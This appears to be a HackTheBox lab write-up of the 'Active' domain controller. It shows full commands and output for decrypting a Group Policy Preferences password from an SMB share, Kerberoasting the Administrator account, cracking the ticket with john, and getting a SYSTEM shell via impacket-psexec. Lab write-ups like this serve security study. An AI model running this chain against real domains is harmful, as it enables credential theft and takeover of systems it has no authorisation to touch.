---
layout: post
title: "HTB - Active"
date: 2026-12-29
categories: [HackTheBox, Windows]
tags: [htb, writeup, windows, active-directory, kerberos, gpp, cpassword, impacket, psexec, privesc]
description: "Replication share exposes a Group Policy Preferences password; a Kerberos ticket for the Administrator's SPN is cracked, and psexec drops a SYSTEM shell."
---

# Enumeration

The target is a Windows Server 2008 R2 SP1 domain controller:

```
53/tcp    open  domain        Microsoft DNS 6.1.7601 (1DB15D39) (Windows Server 2008 R2 SP1)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb)
...
Service Info: Host: DC; OS: Windows
```

SMB message signing is required. `smbmap` with anonymous access shows the only
readable share is the classic **Replication** share:

```bash
smbmap -H 10.10.10.100
```

```
        Disk                    Permissions     Comment
        ADMIN$                  NO ACCESS       Remote Admin
        C$                      NO ACCESS       Default share
        IPC$                    NO ACCESS       Remote IPC
        NETLOGON                NO ACCESS       Logon server share
        Replication             READ ONLY
        SYSVOL                  NO ACCESS       Logon server share
        Users                   NO ACCESS
```

---

# Foothold

## Replication Share — GPP cpassword

The Replication share holds Group Policy data. Recursive download of the
`Policies` tree (with `recurse` and `prompt` off in smbclient) drops a
`Groups.xml` file containing a **Group Policy Preferences** entry — the
well-known "GPP still standing" issue, where the account password is AES-
encrypted with a static, publicly known key:

```bash
smb: \> get \active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\Groups.xml
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<Groups clsid="{3125E937-EB16-4b4c-9934-544FC6D24D26}">
  <User clsid="{DF5F1855-51E5-4d24-8B1A-D9BDE98BA1D1}" name="active.htb\SVC_TGS" ...
    cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ" ...
    userName="active.htb\SVC_TGS"/>
</Groups>
```

`gpp-decrypt` recovers the password:

```bash
gpp-decrypt edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ
GPPstillStandingStrong2k18
```

## User Flag via SMB

The `SVC_TGS` account can read the `Users` share. Its Desktop holds the flag:

```bash
smbclient //10.10.10.100/Users -U "active.htb\\SVC_TGS"
smb: \SVC_TGS\Desktop\> get user.txt
```

```
cat user.txt
17cf186de5702f0361b037b06722216f
```

---

# Privilege Escalation

## Kerberos Roasting — Administrator

`impacket-GetUserSPNs` lists SPN-registered accounts; the Administrator has
one (`active/CIFS:445`) and is a member of **Group Policy Creator Owners**
(another escalation path, not needed here). Requesting and roasting its
Kerberos ticket:

```bash
impacket-GetUserSPNs active.htb/SVC_TGS:GPPstillStandingStrong2k18
```

```
ServicePrincipalName  Name           MemberOf
--------------------  -------------  --------------------------------------------------------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,CN=Users,DC=active,DC=htb
```

Requesting a Kerberos ticket for that SPN and roasting it:

```bash
impacket-GetUserSPNs -request -dc-ip 10.10.10.100 active.htb/SVC_TGS -outputfile hashes.asreproast
```

```bash
john hashes.asreproast --wordlist=/usr/share/wordlists/rockyou.txt
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Ticketmaster1968
```

## SYSTEM via psexec

With Administrator credentials, `psexec` uploads a service binary and spawns a
shell as `NT AUTHORITY\SYSTEM`:

```bash
impacket-psexec administrator:Ticketmaster1968@10.10.10.100
```

```
[*] Found writable share ADMIN$
[*] Uploading file DWSfxXSt.exe
[*] Creating service jeww on 10.10.10.100
[*] Starting service jeww

C:\Windows\system32> whoami
nt authority\system
```